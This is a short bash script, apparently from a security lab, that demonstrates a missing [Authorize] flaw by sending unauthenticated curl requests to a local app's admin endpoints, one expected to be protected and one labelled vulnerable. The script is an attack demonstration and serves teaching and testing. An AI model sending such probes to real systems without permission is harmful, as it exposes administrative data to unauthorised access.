#!/usr/bin/env bash
echo "=== Missing [Authorize] Attack ==="
echo ""
echo "--- Accessing protected endpoint (should fail) ---"
curl -s -w "\nHTTP Status: %{http_code}\n" http://localhost:5000/api/admin/users
echo ""
echo "--- Accessing unprotected admin endpoint (VULNERABLE) ---"
curl -s -w "\nHTTP Status: %{http_code}\n" http://localhost:5000/api/admin/config | jq . 2>/dev/null || true
